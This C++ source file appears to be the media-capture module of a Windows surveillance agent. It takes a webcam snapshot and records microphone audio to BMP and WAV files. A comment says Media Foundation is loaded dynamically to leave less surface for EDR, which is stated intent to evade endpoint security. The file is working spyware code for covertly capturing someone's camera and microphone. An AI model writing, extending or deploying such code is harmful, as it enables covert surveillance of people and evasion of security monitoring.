#include "media_capture.h"
#include "file_utils.h"

#include <windows.h>
#include <mfapi.h>
#include <mfidl.h>
#include <mfreadwrite.h>
#include <initguid.h>
#include <mmdeviceapi.h>
#include <audioclient.h>

#include <algorithm>
#include <cstring>
#include <string>
#include <vector>

// Media Foundation carregado sob demanda: sem imports estaticos de MF.dll,
// MFPlat.dll e MFReadWrite.dll no PE do agente (menos superficie para EDR).
namespace {
struct MfApi {
    HMODULE plat = nullptr;
    HMODULE rw = nullptr;
    decltype(&MFCreateAttributes) create_attributes = nullptr;
    decltype(&MFCreateMediaType) create_media_type = nullptr;
    decltype(&MFEnumDeviceSources) enum_sources = nullptr;
    decltype(&MFStartup) startup = nullptr;
    decltype(&MFShutdown) shutdown = nullptr;
    decltype(&MFCreateSourceReaderFromMediaSource) create_source_reader = nullptr;
    bool ready() {
        if (create_attributes) return true;
        plat = LoadLibraryW(L"mfplat.dll");
        rw = LoadLibraryW(L"mfreadwrite.dll");
        if (plat) {
            create_attributes = reinterpret_cast<decltype(create_attributes)>(
                GetProcAddress(plat, "MFCreateAttributes"));
            create_media_type = reinterpret_cast<decltype(create_media_type)>(
                GetProcAddress(plat, "MFCreateMediaType"));
            enum_sources = reinterpret_cast<decltype(enum_sources)>(
                GetProcAddress(plat, "MFEnumDeviceSources"));
            startup = reinterpret_cast<decltype(startup)>(
                GetProcAddress(plat, "MFStartup"));
            shutdown = reinterpret_cast<decltype(shutdown)>(
                GetProcAddress(plat, "MFShutdown"));
        }
        if (rw) {
            create_source_reader = reinterpret_cast<decltype(create_source_reader)>(
                GetProcAddress(rw, "MFCreateSourceReaderFromMediaSource"));
        }
        return create_attributes && create_media_type && enum_sources &&
               startup && shutdown && create_source_reader;
    }
};
MfApi& mf() {
    static MfApi api;
    return api;
}
}  // namespace

namespace {

bool write_webcam_frame(IMFSourceReader* reader,
                        const std::wstring& path) {
    IMFMediaType* media_type = nullptr;
    if (FAILED(reader->GetCurrentMediaType(
            static_cast<DWORD>(MF_SOURCE_READER_FIRST_VIDEO_STREAM),
            &media_type)) ||
        !media_type) {
        return false;
    }
    UINT32 width = 0;
    UINT32 height = 0;
    if (FAILED(MFGetAttributeSize(media_type, MF_MT_FRAME_SIZE, &width,
                                  &height)) ||
        width == 0 || height == 0) {
        media_type->Release();
        return false;
    }

    bool written = false;
    for (int attempt = 0; attempt < 20 && !written; ++attempt) {
        DWORD stream_index = 0;
        DWORD flags = 0;
        LONGLONG timestamp = 0;
        IMFSample* sample = nullptr;
        const HRESULT result = reader->ReadSample(
            static_cast<DWORD>(MF_SOURCE_READER_FIRST_VIDEO_STREAM), 0,
            &stream_index, &flags, &timestamp, &sample);
        if (FAILED(result)) break;
        if (flags & MF_SOURCE_READERF_ENDOFSTREAM) break;
        if (!sample) {
            Sleep(50);
            continue;
        }

        IMFMediaBuffer* buffer = nullptr;
        if (SUCCEEDED(sample->ConvertToContiguousBuffer(&buffer)) &&
            buffer) {
            BYTE* pixels = nullptr;
            DWORD length = 0;
            if (SUCCEEDED(buffer->Lock(&pixels, nullptr, &length)) &&
                pixels) {
                const DWORD expected = width * height * 4;
                if (length >= expected) {
                    BITMAPFILEHEADER file_header = {};
                    BITMAPINFOHEADER info = {};
                    file_header.bfType = 0x4D42;
                    file_header.bfOffBits =
                        sizeof(file_header) + sizeof(info);
                    file_header.bfSize =
                        file_header.bfOffBits + expected;
                    info.biSize = sizeof(info);
                    info.biWidth = static_cast<LONG>(width);
                    info.biHeight = static_cast<LONG>(height);
                    info.biPlanes = 1;
                    info.biBitCount = 32;
                    info.biCompression = BI_RGB;
                    info.biSizeImage = expected;

                    HANDLE output = CreateFileW(
                        path.c_str(), GENERIC_WRITE, 0, nullptr,
                        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
                    if (output != INVALID_HANDLE_VALUE) {
                        DWORD count = 0;
                        written =
                            WriteFile(output, &file_header,
                                      sizeof(file_header), &count, nullptr) &&
                            WriteFile(output, &info, sizeof(info), &count,
                                      nullptr) &&
                            WriteFile(output, pixels, expected, &count,
                                      nullptr);
                        CloseHandle(output);
                    }
                }
                buffer->Unlock();
            }
            buffer->Release();
        }
        sample->Release();
    }
    media_type->Release();
    return written;
}

bool capture_webcam_frame(const std::wstring& out_dir,
                          MediaCaptureStats& stats) {
    if (!mf().ready()) return false;
    IMFAttributes* attributes = nullptr;
    IMFActivate** devices = nullptr;
    UINT32 device_count = 0;
    if (FAILED(mf().create_attributes(&attributes, 1)) || !attributes) {
        return false;
    }
    attributes->SetGUID(MF_DEVSOURCE_ATTRIBUTE_SOURCE_TYPE,
                        MF_DEVSOURCE_ATTRIBUTE_SOURCE_TYPE_VIDCAP_GUID);
    if (FAILED(mf().enum_sources(attributes, &devices, &device_count)) ||
        device_count == 0) {
        attributes->Release();
        return false;
    }

    IMFMediaSource* source = nullptr;
    if (FAILED(devices[0]->ActivateObject(IID_IMFMediaSource,
                                          reinterpret_cast<void**>(&source))) ||
        !source) {
        for (UINT32 i = 0; i < device_count; ++i) devices[i]->Release();
        CoTaskMemFree(devices);
        attributes->Release();
        return false;
    }

    IMFSourceReader* reader = nullptr;
    bool captured = false;
    if (SUCCEEDED(mf().create_source_reader(source, nullptr,
                                                       &reader)) &&
        reader) {
        IMFMediaType* type = nullptr;
        if (SUCCEEDED(mf().create_media_type(&type)) && type) {
            type->SetGUID(MF_MT_MAJOR_TYPE, MFMediaType_Video);
            type->SetGUID(MF_MT_SUBTYPE, MFVideoFormat_RGB32);
            if (SUCCEEDED(reader->SetCurrentMediaType(
                    static_cast<DWORD>(MF_SOURCE_READER_FIRST_VIDEO_STREAM),
                    nullptr, type))) {
                const std::wstring path =
                    join_path(join_path(out_dir, L"webcam"),
                             L"webcam.bmp");
                captured = write_webcam_frame(reader, path);
                if (captured) {
                    stats.webcam = true;
                    stats.webcam_bytes = file_size_bytes(path);
                }
            }
            type->Release();
        }
        reader->Release();
    }
    source->Shutdown();
    source->Release();
    for (UINT32 i = 0; i < device_count; ++i) devices[i]->Release();
    CoTaskMemFree(devices);
    attributes->Release();
    return captured;
}

bool write_wave_header(HANDLE file, const WAVEFORMATEX* format,
                       DWORD data_size) {
    if (!format) return false;
    const DWORD format_size =
        sizeof(WAVEFORMATEX) + format->cbSize;
    const DWORD chunk_size = 4 + (8 + format_size) + (8 + data_size);
    DWORD written = 0;
    if (!WriteFile(file, "RIFF", 4, &written, nullptr) ||
        !WriteFile(file, &chunk_size, 4, &written, nullptr) ||
        !WriteFile(file, "WAVEfmt ", 8, &written, nullptr) ||
        !WriteFile(file, &format_size, 4, &written, nullptr) ||
        !WriteFile(file, format, format_size, &written, nullptr) ||
        !WriteFile(file, "data", 4, &written, nullptr) ||
        !WriteFile(file, &data_size, 4, &written, nullptr)) {
        return false;
    }
    return true;
}

bool capture_microphone(const std::wstring& out_dir,
                        unsigned seconds,
                        MediaCaptureStats& stats) {
    IMMDeviceEnumerator* enumerator = nullptr;
    IMMDevice* device = nullptr;
    IAudioClient* client = nullptr;
    IAudioCaptureClient* capture = nullptr;
    WAVEFORMATEX* format = nullptr;
    HANDLE file = INVALID_HANDLE_VALUE;
    bool success = false;

    if (FAILED(CoCreateInstance(CLSID_MMDeviceEnumerator, nullptr,
                                CLSCTX_ALL, IID_IMMDeviceEnumerator,
                                reinterpret_cast<void**>(&enumerator)))) {
        return false;
    }
    if (FAILED(enumerator->GetDefaultAudioEndpoint(
            eCapture, eConsole, &device)) ||
        FAILED(device->Activate(IID_IAudioClient, CLSCTX_ALL,
                                nullptr,
                                reinterpret_cast<void**>(&client))) ||
        FAILED(client->GetMixFormat(&format)) || !format) {
        goto cleanup;
    }
    if (FAILED(client->Initialize(AUDCLNT_SHAREMODE_SHARED, 0,
                                  10000000, 0, format, nullptr)) ||
        FAILED(client->GetService(IID_IAudioCaptureClient,
                                  reinterpret_cast<void**>(&capture))) ||
        FAILED(client->Start())) {
        goto cleanup;
    }
    {
        const std::wstring path =
            join_path(join_path(out_dir, L"microphone"),
                     L"microphone.wav");
        file = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE, 0,
                           nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL,
                           nullptr);
        if (file == INVALID_HANDLE_VALUE) goto stop_capture;
        if (!write_wave_header(file, format, 0)) goto stop_capture;

        const ULONGLONG deadline =
            GetTickCount64() + static_cast<ULONGLONG>(seconds) * 1000;
        DWORD data_bytes = 0;
        while (GetTickCount64() < deadline) {
            Sleep(100);
            UINT32 packet = 0;
            if (FAILED(capture->GetNextPacketSize(&packet))) break;
            while (packet > 0) {
                BYTE* data = nullptr;
                UINT32 frames = 0;
                DWORD flags = 0;
                if (FAILED(capture->GetBuffer(&data, &frames, &flags,
                                              nullptr, nullptr))) {
                    break;
                }
                const DWORD bytes =
                    frames * format->nBlockAlign;
                if (bytes > 0 && data &&
                    !(flags & AUDCLNT_BUFFERFLAGS_SILENT)) {
                    DWORD written = 0;
                    if (!WriteFile(file, data, bytes, &written, nullptr) ||
                        written != bytes) {
                        capture->ReleaseBuffer(frames);
                        goto stop_capture;
                    }
                    data_bytes += bytes;
                }
                capture->ReleaseBuffer(frames);
                if (FAILED(capture->GetNextPacketSize(&packet))) break;
            }
        }

        {
            LARGE_INTEGER zero = {};
            SetFilePointerEx(file, zero, nullptr, FILE_BEGIN);
            write_wave_header(file, format, data_bytes);
        }
        stats.microphone = data_bytes > 0;
        success = stats.microphone;
    }

stop_capture:
    client->Stop();
cleanup:
    if (file != INVALID_HANDLE_VALUE) CloseHandle(file);
    if (success) {
        stats.microphone_bytes = file_size_bytes(
            join_path(join_path(out_dir, L"microphone"),
                      L"microphone.wav"));
    }
    if (capture) capture->Release();
    if (format) CoTaskMemFree(format);
    if (client) client->Release();
    if (device) device->Release();
    if (enumerator) enumerator->Release();
    return success;
}

}  // namespace

MediaCaptureStats capture_media(const std::wstring& out_dir,
                                unsigned microphone_seconds) {
    MediaCaptureStats stats;
    ensure_directory(join_path(out_dir, L"webcam"));
    ensure_directory(join_path(out_dir, L"microphone"));

    const HRESULT com = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    if (SUCCEEDED(com)) {
        if (mf().ready() && SUCCEEDED(mf().startup(MF_VERSION, MFSTARTUP_LITE))) {
            capture_webcam_frame(out_dir, stats);
            mf().shutdown();
        }
        capture_microphone(out_dir,
                           std::max(1u, std::min(30u, microphone_seconds)),
                           stats);
        CoUninitialize();
    }
    return stats;
}

bool capture_webcam_only(const std::wstring& out_dir,
                         uint64_t* bytes) {
    if (bytes) *bytes = 0;
    ensure_directory(join_path(out_dir, L"webcam"));
    const HRESULT com = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    bool captured = false;
    if (SUCCEEDED(com)) {
        if (mf().ready() && SUCCEEDED(mf().startup(MF_VERSION, MFSTARTUP_LITE))) {
            MediaCaptureStats stats;
            captured = capture_webcam_frame(out_dir, stats);
            mf().shutdown();
            if (captured && bytes) *bytes = stats.webcam_bytes;
        }
        CoUninitialize();
    }
    return captured;
}

bool capture_microphone_only(const std::wstring& out_dir,
                             unsigned seconds,
                             uint64_t* bytes) {
    if (bytes) *bytes = 0;
    ensure_directory(join_path(out_dir, L"microphone"));
    const HRESULT com = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    bool captured = false;
    if (SUCCEEDED(com)) {
        MediaCaptureStats stats;
        captured = capture_microphone(
            out_dir, std::max(1u, std::min(30u, seconds)), stats);
        if (captured && bytes) *bytes = stats.microphone_bytes;
        CoUninitialize();
    }
    return captured;
}
